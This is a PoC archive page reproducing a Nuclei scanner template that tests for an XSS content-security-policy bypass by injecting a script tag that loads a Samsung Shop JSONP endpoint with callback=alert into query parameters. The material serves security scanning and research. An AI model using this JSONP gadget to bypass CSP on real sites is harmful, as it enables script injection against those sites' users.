---
title: 'samsung-shop-csp-bypass: Content-Security-Policy Bypass - Samsung Shop'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Samsung Shop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/samsung-shop-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/OA-jdUXej12U1S_YYkUmUwSpR1NHNtlJy4Y5aXgoipcD0odUtX008SK8K-Q-DhC3ddvBsLIhSR67bOni_Uf1VjS8jfxdAUNc1sgdBSWhmVeKg68p0-U
references:
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://thehackerblog.com/samsung-com-account-takeover-vulnerability-write-up/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
---

# samsung-shop-csp-bypass: Content-Security-Policy Bypass - Samsung Shop

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OA-jdUXej12U1S_YYkUmUwSpR1NHNtlJy4Y5aXgoipcD0odUtX008SK8K-Q-DhC3ddvBsLIhSR67bOni_Uf1VjS8jfxdAUNc1sgdBSWhmVeKg68p0-U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Samsung Shop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: samsung-shop-csp-bypass

info:
  name: Content-Security-Policy Bypass - Samsung Shop
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,samsung-shop,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "samsung.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: samsung_shop_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://shop.samsung.com/br/_v/private/ng/p4v1/getCartCount?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "samsung_shop_csp_xss == true"
# digest: 4a0a00473045022100b9e59f289e2a3e31878e5c908b668bbc0216fe493df91b47eff8fcba43863cf302204a15f43d0bc31c5b852794c14a59f9f48e9e39b3f9e287eb86558f8a4abc99b6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_samsung-shop-csp-bypass-content-security-policy-bypass-samsung-shop.yaml`](../../pocs/2025/2025_samsung-shop-csp-bypass-content-security-policy-bypass-samsung-shop.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/samsung-shop-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://thehackerblog.com/samsung-com-account-takeover-vulnerability-write-up/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
